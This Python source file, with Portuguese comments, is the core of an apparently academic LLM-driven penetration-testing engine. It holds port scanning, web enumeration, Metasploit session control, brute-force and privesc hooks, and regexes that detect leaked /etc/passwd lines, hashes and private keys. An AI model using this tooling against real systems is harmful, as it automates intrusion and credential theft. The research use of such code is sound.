# -*- coding: utf-8 -*-
"""AttackEngine: nucleo compartilhado de ataque (Fase 1 do refactor).

Contem toda a maquinaria que opera sobre UM alvo JA reconhecido (self.services/
open_ports/os_hint ja definidos): o loop de decisao por porta (FASE 2->3),
exploit/brute/enum/manual (TIER A/B/C), schema+enum, auto-correcao, ledger de
motor, evidencias, timeouts adaptativos, session_exec, loot (FASE 4), privesc
(FASE 5), narrativa explain, hooks de run_state e relatorio.

As subclasses fazem o RECONHECIMENTO e chamam self.attack_target():
  - SingleTargetPipeline (pipe_v4.py): recon de 1 IP.
  - MultiTargetPipeline (pipe_multi.py): varredura CIDR + selecao do alvo pela IA.
Comportamento preservado: attack_target() e o corpo do antigo
PentestPipeline.run() a partir da FASE 2, sem alteracao.
"""
import time
import json
import re
import sys
import os
import datetime
import socket
import concurrent.futures
import ipaddress

sys.path.append(os.path.dirname(os.path.abspath(__file__)))
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

os.environ["ANONYMIZED_TELEMETRY"] = "False"

from src.metasploit_client import MetasploitClient
from src.llm_client import LLMClient
from src.rag_engine import RagEngine
from src.pipeline_common import PipelineBase, resolve_target
from src import recon, wordlists
from src import llm_schema
from src.run_state import RunState
from src.llm_metrics import METRICS

# --- COLORS ---
C_RED, C_GREEN, C_YELLOW, C_BLUE, C_RESET = "\033[91m", "\033[92m", "\033[93m", "\033[94m", "\033[0m"
C_BOLD, C_CYAN, C_MAGENTA = "\033[1m", "\033[96m", "\033[95m"

# --- CONFIG ---
LOOT_DIR = "/app/data/logs"
WORDLIST_PATH = "/app/data/credentials.txt"
API_KEY_PATH = "/app/config/api_key.txt"

os.makedirs(LOOT_DIR, exist_ok=True)


# ---------------------------------------------------------------------------
# PORTAO DE PROVA (TIER C manual) — rigor cientifico do "PWNED"
# ---------------------------------------------------------------------------
# PROBLEMA que isto corrige: no TIER C o proprio LLM declarava o success_check e
# o motor so fazia `check in output`. Logo, substrings de pagina benigna (o campo
# CSRF 'user_token' da pagina de LOGIN, o cabecalho 'Location:' de um 302, a
# palavra 'Welcome') eram aceitas como invasao -> FALSOS POSITIVOS que inflam a
# taxa de PWNED e contaminam a comparacao RAG vs baseline.
#
# Agora a confirmacao e DETERMINISTICA e independe do que o LLM "declara":
#   CANARY  — o alvo refletiu um token aleatorio que so poderia sair via execucao
#             no alvo (prova mais forte, inforjavel por pagina estatica).
#   TOKEN   — JWT emitido pelo alvo, payload decodificado (via _extract_proof).
#   STRONG  — sinal deterministico de execucao/vazamento na resposta (uid=, linha
#             do /etc/passwd, hash de senha, chave privada, prompt de shell...).
#   MEDIUM  — success_check presente, NAO-boilerplate e especifico (zona cinza:
#             conta como acesso, mas a forca fica registrada p/ filtrar no artigo).
#   WEAK    — success_check e boilerplate de pagina benigna -> REJEITADO (nao PWNED).
#   NONE    — success_check ausente da resposta -> sem prova.

# Substrings que, isoladas, NUNCA provam exploracao (aparecem em paginas normais).
_WEAK_CHECKS = {
    "user_token", "location:", "location", "welcome", "login", "logout", "home",
    "dashboard", "html", "<html", "<!doctype", "doctype", "<head", "<body",
    "<title", "</html>", "</body>", "200 ok", "302 found", "301 moved",
    "set-cookie", "phpsessid", "jsessionid", "content-type", "content-length",
    "server:", "date:", "connection:", "x-powered-by", "<form", "<input",
    "<div", "<meta", "<script", "favicon", "href", "dvwa", "success", "true",
    "false", "ok", "admin", "user", "username", "password", "session", "cookie",
    "token", "csrf", "authentication", "auth", "200", "302", "301", "403",
    "401", "404", "error", "page",
}

# Sinais DETERMINISTICOS de execucao de codigo / vazamento no alvo (independem do
# success_check declarado pelo LLM). Casar qualquer um => STRONG.
_STRONG_PROOF_RE = [
    r"uid=\d+\([^)]*\)\s+gid=\d+",          # saida real de `id`: uid=0(root) gid=0(root)
    r"\buid=\d+\(",
    r"^root:.*:0:0:",                        # linha root do /etc/passwd
    r":[0-9]+:[0-9]+:[^:]*:/[^:]*:/(bin|usr)/", # qualquer linha de /etc/passwd
    r"\bmeterpreter\b",
    r"nt authority\\system",
    r"microsoft windows \[version",
    r"\$2[aby]\$\d\d\$[./A-Za-z0-9]{53}",    # bcrypt
    r"\$6\$[./A-Za-z0-9]{8,}",               # sha512-crypt
    r"\$1\$[./A-Za-z0-9]{8,}",               # md5-crypt
    r"-----BEGIN (?:RSA |OPENSSH |EC |DSA )?PRIVATE KEY-----",
    r"\b[0-9a-f]{32}\b[^0-9a-f].*\b[0-9a-f]{32}\b",  # >=2 hashes md5-like (dump)
]
_STRONG_PROOF_RE = [re.compile(rx, re.I | re.M) for rx in _STRONG_PROOF_RE]


def _is_weak_check(check):
    """True se o success_check for boilerplate de pagina benigna (nao e prova)."""
    c = (check or "").strip().lower()
    if len(c) < 4:
        return True
    if c in _WEAK_CHECKS:
        return True
    if re.fullmatch(r"</?[a-z][a-z0-9]*\s*/?>?", c):       # tag HTML solta
        return True
    if re.fullmatch(r"[a-z][a-z0-9-]*:", c):               # nome de header HTTP
        return True
    if re.fullmatch(r"http/\d(?:\.\d)?.*|\d{3}", c):       # status/codigo HTTP
        return True
    return False


def _strip_command_echo(output, cmd):
    """Remove da saida as linhas que sao apenas uma REPRODUCAO do comando enviado
    (eco de shell com 'set -x', prompts '$ '/'+ ', e sobretudo tracebacks que
    reimprimem o codigo-fonte). Sem isto, um canary/substring embutido NO PROPRIO
    comando casa consigo mesmo quando o comando falha e e ecoado de volta — um
    falso positivo (ex.: SyntaxError de um python3 -c que nunca executou). A prova
    so vale no que resta: a resposta REAL do alvo, que nao e trecho do comando."""
    norm_cmd = re.sub(r"\s+", " ", cmd or "").strip()
    if not norm_cmd:
        return output or ""
    kept = []
    for line in (output or "").splitlines():
        s = re.sub(r"\s+", " ", line).strip()
        s = re.sub(r"^[+$>\s]+", "", s)        # tira prefixo de trace/prompt do shell
        # Remove so a REPRODUCAO SUBSTANCIAL do comando (>=30 chars), p/ matar o
        # eco de um comando que falhou e foi reimpresso (traceback/set -x). NAO
        # remove um token curto (ex.: o proprio canary 'RAGSPLOIT_xxxx' numa linha
        # isolada) que o ALVO ecoou de volta via command-injection — esse e prova
        # legitima, mesmo que o canary tambem apareca dentro do payload do comando.
        if len(s) >= 30 and (s in norm_cmd or norm_cmd in s):
            continue
        kept.append(line)
    return "\n".join(kept)


def classify_manual_proof(check, output, canary=""):
    """Classifica a FORCA da prova de uma rodada do TIER C, de forma deterministica.
    Retorna (verified: bool, strength: str, reason: str). Ver tabela acima.
    OBS: 'output' deve vir JA sem o eco do comando (use _strip_command_echo antes),
    senao um canary/substring embutido no proprio comando casa consigo mesmo."""
    out = output or ""
    if canary and canary.lower() in out.lower():
        return True, "CANARY", ("canary '%s' refletido pelo alvo: execucao de "
                                "codigo NO ALVO confirmada" % canary)
    for rx in _STRONG_PROOF_RE:
        m = rx.search(out)
        if m:
            return True, "STRONG", ("sinal deterministico de execucao/vazamento na "
                                    "resposta: '%s'" % m.group(0)[:60])
    check = (check or "").strip()
    if not check:
        return False, "NONE", "nenhum success_check declarado"
    if check not in out:
        return False, "NONE", "success_check '%s' ausente na resposta" % check
    if _is_weak_check(check):
        return False, "WEAK", ("success_check '%s' e boilerplate de pagina benigna "
                               "(presente mesmo SEM exploracao): nao e prova" % check)
    return True, "MEDIUM", ("success_check '%s' presente, nao-boilerplate e especifico"
                            % check)


class AttackEngine(PipelineBase):
    def __init__(self, attacker_ip, use_rag=True, allow_brute=True,
                 resume=False, explain=False, objective="foothold",
                 shuffle_ports=False):
        self.attacker_ip = attacker_ip
        self.use_rag = use_rag
        self.allow_brute = allow_brute
        self.resume = resume
        self.explain = explain
        # Anti-vies: embaralha a ordem dos servicos na fila de ataque. No
        # foothold (para no 1o acesso), ordem fixa faz o shell cair sempre no
        # mesmo servico; aleatoria distribui o "1o shell" entre repeticoes.
        self.shuffle_ports = shuffle_ports
        # OBJETIVO da run autonoma (sem escolha manual de porta):
        #   foothold         - MODO 1 (default): para no PRIMEIRO acesso.
        #   coverage_map     - MODO 2a: varre TODOS os servicos e mapeia as CVEs
        #                      candidatas por servico (IA+RAG), SEM explorar.
        #   coverage_exploit - MODO 2b: tenta explorar CADA servico (nao para no
        #                      primeiro acesso).
        self.objective = objective if objective in (
            "foothold", "coverage_map", "coverage_exploit") else "foothold"
        self.coverage = {}  # por porta: {service, candidates[], ...} (modo cobertura)
        # target_ip/only_port sao definidos pela subclasse ANTES do super().__init__
        if not hasattr(self, "target_ip"):
            self.target_ip = None
        if not hasattr(self, "only_port"):
            self.only_port = None

        print("=== INICIALIZANDO ATTACK ENGINE (RAGSPLOIT) ===")
        print(f"[*] IP do Atacante (LHOST): {self.attacker_ip}")
        print(f"[*] Logs serao salvos em: {LOOT_DIR}")
        print(f"[*] Modo RAG: {'HABILITADO' if self.use_rag else 'DESATIVADO (LLM pura / baseline)'}")
        print(f"[*] Brute force: {'HABILITADO' if self.allow_brute else 'DESATIVADO (so exploits)'}")
        _obj_txt = {"foothold": "FOOTHOLD (para no 1o acesso)",
                    "coverage_map": "COBERTURA/MAPA DE CVEs (todos os servicos, sem exploit)",
                    "coverage_exploit": "COBERTURA/EXPLOIT (explora todos os servicos)"}
        print(f"[*] Objetivo: {_obj_txt.get(self.objective, self.objective)}")
        if self.shuffle_ports:
            print("[*] Ordem dos servicos: ALEATORIA (anti-vies em repeticoes)")

        self.setup_api_key()

        try:
            self.msf = MetasploitClient(password="msfpass", server="192.168.70.20")
            with open(os.devnull, 'w') as fnull:
                old_stderr = sys.stderr
                sys.stderr = fnull
                try:
                    self.llm = LLMClient()
                    self.rag = RagEngine() if self.use_rag else None
                finally:
                    sys.stderr = old_stderr
        except Exception as e:
            print(f"[CRITICO] Falha ao iniciar componentes: {e}")
            sys.exit(1)

        self.history = []
        self.open_ports = {}
        self.session_id = None
        self.manual_access = None  # TIER C: foothold manual (sem sessao MSF)
        self.found_creds = []  # creds obtidas (brute) p/ reuso e chaining
        self._blocked_ports = set()  # portas cujo host bloqueou conexoes
        self.evidence = {}
        self.engine_ledger = {}  # por porta: qual motor atacou (MSF vs TIER C) e porque
        self.explain_steps = []  # item 7: narrativa didatica por porta
        self.kb_snapshot = None  # item 8: versao do KB usada nesta run
        self.state = None        # item 5: estado persistente p/ resume
        self.timeouts = self._init_timeouts()  # item 3: politica de timeouts
        self._rtt_factor = 1.0   # item 3: multiplicador adaptativo (medido no alvo)

    # --- item 3: TIMEOUTS ADAPTATIVOS -------------------------------------
    def _init_timeouts(self):
        """Orcamento de tempo por tipo de operacao (segundos). Base configuravel
        por env; escalada em runtime pelo RTT medido ate o alvo (_rtt_factor)."""
        def _g(name, default):
            try:
                return int(os.getenv(name, str(default)))
            except Exception:
                return default
        return {
            "enumeration": _g("RS_T_ENUM", 30),
            "exploit": _g("RS_T_EXPLOIT", 40),       # leitura do run_module do exploit
            "exploit_wait": _g("RS_T_EXPLOIT_WAIT", 20),  # espera a sessao surgir
            "brute": _g("RS_T_BRUTE", 300),
            "manual_cmd": _g("RS_T_MANUAL", 90),
            "privesc": _g("RS_T_PRIVESC", 40),
            "session_cmd": _g("RS_T_SESSION", 20),
        }

    def _t(self, kind):
        """Timeout adaptativo p/ um tipo: base * fator de RTT, com teto por tipo."""
        base = self.timeouts.get(kind, 30)
        val = int(round(base * self._rtt_factor))
        return max(base, min(val, base * 4))   # nunca abaixo da base, teto 4x

    def _measure_rtt(self):
        """Mede o RTT TCP ate uma porta aberta do alvo e define _rtt_factor.
        Alvo lento/distante -> timeouts maiores (ate 3x). Generico (nao e logica
        de ataque): so dimensiona esperas."""
        ports = list(self.open_ports.keys()) if self.open_ports else []
        if not ports:
            return
        samples = []
        for p in ports[:3]:
            try:
                t0 = time.time()
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(3.0)
                if s.connect_ex((self.target_ip, int(p))) == 0:
                    samples.append(time.time() - t0)
                s.close()
            except Exception:
                pass
        if samples:
            rtt = sum(samples) / len(samples)
            # 50ms como baseline (fator 1.0); 150ms -> ~3x; teto 3x.
            self._rtt_factor = max(1.0, min(3.0, rtt / 0.05))
            if self._rtt_factor > 1.05:
                print(f"{C_YELLOW}[TIMEOUT] RTT medio {rtt*1000:.0f}ms -> fator "
                      f"adaptativo {self._rtt_factor:.1f}x nos timeouts.{C_RESET}")

    def _checkpoint(self):
        """Persiste o estado atual (creds/ledger/acesso) p/ resume (item 5)."""
        if not self.state:
            return
        self.state.set_creds(self.found_creds)
        self.state.set_ledger(self.engine_ledger)
        self.state.set_access(session_id=self.session_id,
                              manual_port=(self.manual_access or {}).get("port")
                              if self.manual_access else None)
        self.state.save()
    
    def check_port(self, port):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.7) 
            if sock.connect_ex((self.target_ip, port)) == 0:
                sock.close()
                return port
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1.0)
            if sock.connect_ex((self.target_ip, port)) == 0:
                sock.close()
                return port
        except: pass
        return None

    def fast_python_scan(self):
        open_ports_found = []
        ports = list(range(1, 6000)) + list(range(20000, 30000))
        print(f"{C_YELLOW}[*] Escaneando {len(ports)} portas...{C_RESET}")
        with concurrent.futures.ThreadPoolExecutor(max_workers=100) as executor:
            future_to_port = {executor.submit(self.check_port, p): p for p in ports}
            for future in concurrent.futures.as_completed(future_to_port):
                p = future.result()
                if p: open_ports_found.append(str(p))
        return sorted(open_ports_found, key=int)

    def get_service_banner(self, port):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((self.target_ip, int(port)))
            try:
                banner = s.recv(1024).decode('utf-8', errors='ignore').strip()
                if banner:
                    s.close()
                    return re.sub(r'[^\x20-\x7E]', '', banner)
            except socket.timeout: pass

            try:
                s.send(b'HEAD / HTTP/1.0\r\n\r\n')
                banner = s.recv(1024).decode('utf-8', errors='ignore').strip()
                s.close()
                clean = re.sub(r'[^\x20-\x7E]', '', banner)
                return clean if clean else "Unknown Service"
            except:
                s.close()
                return "No Banner"
        except: return "No Banner"

    def _extract_proof(self, output):
        """Prova DETERMINISTICA a partir da resposta do servidor (sem LLM): se a
        resposta contem um JWT (header.payload.signature), decodifica o PAYLOAD
        (base64url) e devolve os campos sensiveis (email/role/isAdmin/id). Serve
        para qualquer app que emita JWT, nao so o alvo atual. Sem JWT -> ""."""
        import base64, json as _json, re as _re
        if not output:
            return ""
        m = _re.search(r"([A-Za-z0-9_-]{10,})\.([A-Za-z0-9_-]{16,})(?:\.[A-Za-z0-9_-]*)?", output)
        if not m:
            return ""
        seg = m.group(2)
        seg += "=" * (-len(seg) % 4)   # corrige padding base64url
        try:
            payload = _json.loads(base64.urlsafe_b64decode(seg).decode("latin-1", "ignore"))
        except Exception:
            return ""
        data = payload.get("data", payload) if isinstance(payload, dict) else {}
        if not isinstance(data, dict):
            data = {}
        campos = {k: data.get(k) for k in ("id", "username", "email", "role",
                  "isAdmin", "deluxeToken") if k in data}
        resumo = ", ".join("%s=%s" % (k, v) for k, v in campos.items()) or "(payload sem campos de identidade)"
        return "JWT emitido pelo servidor; payload decodificado (base64url) -> " + resumo

    def save_evidence_file(self, port, request, success_check, response, proof="",
                           strength="", reason=""):
        """Salva um artefato de EVIDENCIA por foothold: requisicao enviada +
        resposta crua do servidor + prova decodificada. Entregavel p/ a banca."""
        now = datetime.datetime.now()
        safe_ip = self.target_ip.replace(".", "_")
        fn = "evidence_%s_%s_%s.txt" % (safe_ip, port, now.strftime("%Y-%m-%d_%H-%M-%S"))
        fp = os.path.join(LOOT_DIR, fn)
        blk = [
            "=" * 60, "EVIDENCIA DE EXPLORACAO MANUAL (TIER C)", "=" * 60,
            "DATA: %s" % now, "ALVO: %s:%s" % (self.target_ip, port),
            "MOTOR: MANUAL (TIER C / guiado por RAG) - sem modulo Metasploit",
        ]
        if strength:
            blk += ["FORCA DA PROVA: %s%s" % (strength,
                    (" (%s)" % reason) if reason else "")]
        blk += [
            "-" * 60, "REQUISICAO ENVIADA (comando executado no atacante):", request,
            "-" * 60, "PROVA (substring exigida presente na resposta): '%s'" % success_check,
            "-" * 60, "RESPOSTA CRUA DO SERVIDOR:", (response or "")[:4000],
        ]
        if proof:
            blk += ["-" * 60, "PROVA DECODIFICADA (deterministica):", proof]
        blk.append("=" * 60)
        with open(fp, "w") as f:
            f.write("\n".join(blk))
        print(f"{C_GREEN}[EVIDENCIA] artefato salvo: {fp}{C_RESET}")
        return fp

    def record_engine(self, port, engine, strategy="", detail="", outcome=None):
        """Registra/atualiza, por porta, o MOTOR usado e o porque (rastreabilidade
        de pesquisa). engine = METASPLOIT (TIER A/B) ou MANUAL (TIER C/RAG)."""
        if not hasattr(self, "engine_ledger") or self.engine_ledger is None:
            self.engine_ledger = {}
        e = self.engine_ledger.get(str(port), {"port": str(port)})
        e["engine"] = engine
        if strategy: e["strategy"] = strategy
        if detail: e["detail"] = detail
        if outcome is not None: e["outcome"] = outcome
        self.engine_ledger[str(port)] = e

    def render_engine_ledger(self):
        """Linhas (log + relatorio) que deixam EXPLICITO, por porta, qual motor
        executou: METASPLOIT (quando ha modulo) vs EXPLORACAO MANUAL TIER C
        (guiada por RAG, nos casos que o Metasploit nao cobre)."""
        out = ["", "[MOTOR DE EXPLORACAO POR PORTA]",
               "  (MSF = via Metasploit/modulo | MANUAL = TIER C guiado por RAG, sem modulo MSF)"]
        led = getattr(self, "engine_ledger", None) or {}
        if not led:
            out.append("  (nenhuma decisao de ataque registrada)")
            return out
        for p in sorted(led, key=lambda x: int(x) if str(x).isdigit() else 0):
            e = led[p]
            out.append("  - porta %s: MOTOR=%s | estrategia=%s | %s | resultado=%s" % (
                p, e.get("engine", "?"), e.get("strategy", "?"),
                e.get("detail", ""), e.get("outcome", "(sem acesso)")))
        return out

    # --- item 7: MODO EXPLAIN (narrativa didatica) -----------------------
    def _rag_card_names(self, rag_context):
        """Nomes dos cards do RAG que entraram no prompt (linhas NAME:/=== titulo ===)."""
        names = []
        for ln in (rag_context or "").splitlines():
            t = ln.strip()
            m = re.match(r"^NAME:\s*(.+)$", t)
            if m:
                nm = m.group(1).strip()[:80]
                if nm and nm not in names:
                    names.append(nm)
            elif t.startswith("=== ") and t.endswith(" ==="):
                nm = t.strip("= ").strip()[:80]
                if nm and nm not in names:
                    names.append(nm)
        return names[:8]

    def add_explain_step(self, port, banner, strategy, engine, confidence,
                         reason, rag_context):
        """Registra o 'porque' de uma decisao por porta para a narrativa didatica."""
        self.explain_steps.append({
            "port": str(port),
            "service": banner,
            "strategy": strategy,
            "engine": engine,
            "confidence": confidence,
            "reason": reason or "(sem justificativa)",
            "rag_cards": self._rag_card_names(rag_context) if self.use_rag else [],
            "rag_enabled": bool(self.use_rag),
            "outcome": "pendente",
            "proof": "",
        })

    def update_explain_outcome(self, port, outcome, proof=""):
        for st in reversed(self.explain_steps):
            if st["port"] == str(port):
                st["outcome"] = outcome
                if proof:
                    st["proof"] = proof
                return

    def generate_explain_report(self):
        """Escreve uma narrativa em Markdown explicando CADA decisao (recon -> RAG
        -> raciocinio do LLM -> motor -> resultado). Serve ao caso de uso de
        APRENDIZADO: transforma a run num artefato de ensino."""
        if not self.explain_steps:
            return None
        now = datetime.datetime.now()
        safe_ip = self.target_ip.replace(".", "_")
        fp = os.path.join(LOOT_DIR, f"explain_{safe_ip}_{now.strftime('%Y-%m-%d_%H-%M-%S')}.md")
        pwned = bool(self.session_id or self.manual_access)
        L = []
        L.append(f"# Narrativa da exploracao — {self.target_ip}")
        L.append("")
        L.append(f"- **Data:** {now:%Y-%m-%d %H:%M:%S}")
        L.append(f"- **Resultado final:** {'PWNED' if pwned else 'sem acesso'}")
        L.append(f"- **RAG:** {'habilitado' if self.use_rag else 'desativado (baseline)'}")
        if self.kb_snapshot:
            L.append(f"- **Snapshot do KB:** modelo `{self.kb_snapshot.get('embedding_model')}`, "
                     f"{self.kb_snapshot.get('vector_count')} vetores, "
                     f"fontes sha256 `{self.kb_snapshot.get('sources_sha256')}`")
        L.append(f"- **Portas abertas:** {', '.join(str(p) for p in self.open_ports)}")
        L.append("")
        L.append("Cada secao abaixo mostra, para uma porta: o que o recon viu, quais "
                 "cards do conhecimento (RAG) guiaram a decisao, o raciocinio do "
                 "modelo, qual motor executou (Metasploit ou TIER C manual) e o que "
                 "aconteceu. A decisao vem SEMPRE do LLM sobre o contexto — nao ha "
                 "regra fixa por porta.")
        L.append("")
        for i, st in enumerate(self.explain_steps, 1):
            L.append(f"## {i}. Porta {st['port']} — {st['service']}")
            L.append("")
            L.append(f"**Decisao do modelo:** `{st['strategy']}` "
                     f"(confianca {st['confidence']}) · **motor:** {st['engine']}")
            L.append("")
            if st["rag_enabled"]:
                if st["rag_cards"]:
                    L.append("**Conhecimento (RAG) que embasou a decisao:**")
                    for c in st["rag_cards"]:
                        L.append(f"- {c}")
                else:
                    L.append("**Conhecimento (RAG):** nenhum card nomeado recuperado "
                             "para esta porta.")
            else:
                L.append("**Conhecimento (RAG):** desativado nesta run (baseline do "
                         "modelo puro).")
            L.append("")
            L.append("**Raciocinio do modelo:**")
            L.append(f"> {st['reason']}")
            L.append("")
            L.append(f"**Resultado:** {st['outcome']}")
            if st["proof"]:
                L.append("")
                L.append(f"**Prova:** {st['proof']}")
            L.append("")
        try:
            with open(fp, "w", encoding="utf-8") as f:
                f.write("\n".join(L))
            print(f"{C_GREEN}[EXPLAIN] narrativa didatica salva: {fp}{C_RESET}")
            if self.explain:
                print(f"\n{C_CYAN}{'='*60}\n[MODO EXPLAIN]\n{'='*60}{C_RESET}")
                print("\n".join(L))
        except Exception as e:
            print(f"{C_RED}[EXPLAIN] nao salvou narrativa: {e}{C_RESET}")
        return fp

    # --- RELATORIO ---
    def generate_text_report(self):
        now = datetime.datetime.now()
        safe_ip = self.target_ip.replace(".", "_")
        filename = f"{safe_ip}_{now.strftime('%Y-%m-%d_%H-%M-%S')}.txt"
        filepath = os.path.join(LOOT_DIR, filename)
        
        eng_lines = self.render_engine_ledger()
        for _el in eng_lines:
            print(f"{C_MAGENTA}{_el}{C_RESET}")   # tambem ao vivo nos logs
        kb = getattr(self, "kb_snapshot", None)
        kb_line = "KB SNAPSHOT: (RAG desativado)"
        if kb:
            kb_line = ("KB SNAPSHOT: modelo=%s | vetores=%s | fontes=%s | sha256=%s" % (
                kb.get("embedding_model"), kb.get("vector_count"),
                kb.get("sources_files"), kb.get("sources_sha256")))
        if self.objective == "coverage_map":
            status = "ASSESSMENT (mapa de CVEs por servico)"
        elif self.session_id or self.manual_access:
            status = "PWNED"
        else:
            status = "FALHA"
        cov_lines = self.render_coverage()
        for _cl in cov_lines:
            print(f"{C_CYAN}{_cl}{C_RESET}")
        lines = [
            "="*50, "RELATORIO FINAL", "="*50,
            f"DATA: {now}", f"STATUS: {status}",
            f"OBJETIVO: {self.objective}", "-"*50,
            f"PORTAS: {list(self.open_ports.keys())}",
            kb_line,
        ] + eng_lines + cov_lines + ["\n[HISTORICO]"] + [f"- {h}" for h in self.history]

        ev = getattr(self, 'evidence', {}) or {}
        loot = ev.get("loot")
        if loot:
            lines.append("")
            lines.append("[LOOT POS-EXPLORACAO]")
            for k in ("id", "os", "sudo", "suid", "network", "cron", "hashes"):
                v = loot.get(k)
                if v:
                    lines.append("--- %s ---" % k.upper())
                    lines.append(str(v)[:1200])
        mp = ev.get("manual_proof")
        if ev.get("shell_info") or mp:
            lines.append("")
            lines.append("[EVIDENCIAS]")
            if ev.get("shell_info"):
                lines.append("--- Sessao Metasploit (comando executado no shell do ALVO) ---")
                lines.append("SHELL INFO: %s" % ev["shell_info"])
            if ev.get("privesc"):
                lines.append("PRIVESC CMD: %s" % ev["privesc"].get("command", ""))
                lines.append((ev["privesc"].get("output", "") or "")[:800])
            if mp:
                lines.append("--- Exploracao manual TIER C: PROVA HTTP request/response ---")
                lines.append("PORTA: %s" % mp.get("port"))
                lines.append("REQUISICAO ENVIADA:")
                lines.append("  %s" % mp.get("request", ""))
                lines.append("PROVA (success_check casado na resposta): '%s'" % mp.get("success_check", ""))
                lines.append("RESPOSTA CRUA DO SERVIDOR:")
                lines.append((mp.get("response", "") or "")[:4000])
                if mp.get("proof"):
                    lines.append("PROVA DECODIFICADA (deterministica): %s" % mp["proof"])

        try:
            with open(filepath, "w") as f: f.write("\n".join(lines))
            print(f"\n{C_GREEN}{'='*60}")
            print(f" [LOG] RELATORIO SALVO: {filepath}")
            print(f"{'='*60}{C_RESET}\n")
        except Exception as e:
            print(f"{C_RED}[ERRO LOG] Nao foi possivel salvar relatorio: {e}{C_RESET}")

        # Registro por-run p/ estatisticas de pesquisa (telemetria + resultado).
        try:
            METRICS.write_run_record(
                status=("PWNED" if (self.session_id or self.manual_access) else "FALHA"),
                target=self.target_ip,
                attacker=getattr(self, "attacker_ip", None),
                rag_enabled=getattr(self, "use_rag", True),
                kb_snapshot=getattr(self, "kb_snapshot", None),
                # Sessao MSF e prova direta; foothold manual carrega a forca do portao.
                proof_strength=("MSF_SESSION" if self.session_id
                                else (self.manual_access or {}).get("proof_strength")),
            )
        except Exception:
            pass

    def session_exec(self, cmd, timeout=None):
        """Executa UM comando na sessao MSF pelo console:
        'sessions -c <cmd> -i <sid>'. Caminho unico e confiavel para shell e
        meterpreter (substitui shell_write/shell_read, que eram instaveis).
        Faz quoting POSIX seguro do comando (aspas simples + escape de ').
        timeout=None usa o orcamento adaptativo de 'session_cmd' (item 3)."""
        if not self.session_id:
            return ""
        if timeout is None:
            timeout = self._t("session_cmd")
        safe = "'" + str(cmd).replace("'", "'\\''") + "'"
        line = "sessions -c %s -i %s" % (safe, self.session_id)
        try:
            return self.msf.execute_command(line, timeout=timeout) or ""
        except Exception as e:
            return "[erro session_exec: %s]" % e

    def enter_interactive_mode(self):
        if not self.session_id: return
        print(f"\n{C_MAGENTA}=== MODO INTERATIVO (SESSAO {self.session_id}) ==={C_RESET}")
        while True:
            try:
                cmd = input(f"{C_BOLD}{C_BLUE}Shell@{self.target_ip} > {C_RESET}")
                if cmd.lower() in ['exit', 'quit']:
                    print(f"{C_YELLOW}[*] Encerrando interacao.{C_RESET}")
                    break
                if not cmd.strip(): continue
                out = self.session_exec(cmd)
                if out: print(f"{C_GREEN}{out.strip()}{C_RESET}")
            except: break

    def _is_web(self, port, banner):
        """A porta serve HTTP(S)? Decidido pela DETECCAO DE SERVICO do nmap (-sV),
        nao por uma lista de portas hardcoded: o recon rotula http/https/
        http-proxy/http-alt/ssl|http etc. Assim nenhuma porta recebe tratamento
        especial - vale o que o reconhecimento identificou no alvo."""
        try:
            svc = (self.services.get(port, {}).get("service", "") or "").lower()
        except Exception:
            svc = ""
        b = (banner or "").lower()
        return (self.services.get(port, {}).get("is_http", False)
                or "http" in svc or "www" in svc or "http" in b)

    def web_enumerate(self, port):
        """RECON WEB: COLETA informacao (nao decide o ataque). Enumeracao NATIVA
        (urllib) que funciona em QUALQUER porta/SPA mesmo quando o nmap nao
        reconhece o servico (portrule http-* falha): pagina raiz + headers/Server,
        titulo, robots/sitemap, bundles JS de SPA e rotas extraidas deles, e probe
        de endpoints comuns. Complementa com nmap NSE http-* (util em http padrao:
        acha /dav, http-enum) e faz merge dos achados."""
        import ssl
        from urllib.request import Request, urlopen
        from urllib.error import HTTPError, URLError
        from urllib.parse import urljoin, urlparse
        info = self.services.get(port, {}) if hasattr(self, "services") else {}
        scheme = "https" if "https" in str(info.get("service", "")).lower() else "http"
        base = "%s://%s:%s" % (scheme, self.target_ip, port)
        ctx = ssl._create_unverified_context()
        findings, seen = [], set()

        def _add(line):
            line = (line or "").strip()
            if line and line not in seen:
                seen.add(line); findings.append(line)

        def _get(path, limit=200000):
            try:
                req = Request(base + path, headers={"User-Agent": "ragsploit-recon",
                                                    "Accept": "*/*"})
                r = urlopen(req, timeout=6, context=ctx)
                return r.getcode(), dict(r.headers), r.read(limit)
            except HTTPError as e:
                try: body = e.read(limit)
                except Exception: body = b""
                return e.code, dict(getattr(e, "headers", {}) or {}), body
            except Exception:
                return None, {}, b""

        code, hdrs, body = _get("/")
        if code is not None:
            _add("GET / -> HTTP %s" % code)
            for h in ("Server", "X-Powered-By", "WWW-Authenticate", "DAV",
                      "Allow", "Set-Cookie", "Content-Security-Policy"):
                v = hdrs.get(h)
                if v: _add("%s: %s" % (h, str(v)[:160]))
            html = body.decode("latin-1", "ignore")
            mt = re.search(r"(?is)<title[^>]*>(.*?)</title>", html)
            if mt: _add("title: " + re.sub(r"\s+", " ", mt.group(1)).strip()[:120])
            for mg in re.finditer(r"(?i)(generator|application-name)\W+content=\"([^\"]+)\"", html):
                _add("meta %s: %s" % (mg.group(1), mg.group(2)[:80]))
            scripts = re.findall(r"(?i)<script[^>]+src=\"([^\"]+)\"", html)
            for p in ("/robots.txt", "/sitemap.xml"):
                c2, _h2, b2 = _get(p, 8000)
                if c2 and 200 <= c2 < 300 and b2.strip():
                    _txt = b2.decode("latin-1", "ignore"); _low = _txt.lower()
                    if "<!doctype html" in _low or "<html" in _low:
                        continue   # SPA devolve index.html p/ rota inexistente: ignora
                    for ln in _txt.splitlines()[:15]:
                        ln = ln.strip()
                        if ln and not ln.startswith("#"): _add("%s: %s" % (p, ln[:120]))
            routes = set()
            for srcn in scripts[:8]:
                try: u = urljoin(base + "/", srcn)
                except Exception: continue
                pu = urlparse(u)
                if pu.hostname and pu.hostname != str(self.target_ip): continue
                sp = (pu.path or "/").split("?")[0]
                if not sp.endswith(".js"): continue
                c3, _h3, b3 = _get(sp, 3000000)
                if c3 and 200 <= c3 < 300:
                    js = b3.decode("latin-1", "ignore")
                    pat = (r"[\"'`](/?(?:rest|api|graphql|ftp|administration|profile|"
                           r"redirect|b2b|metrics|snippets|dataerasure|promotion|"
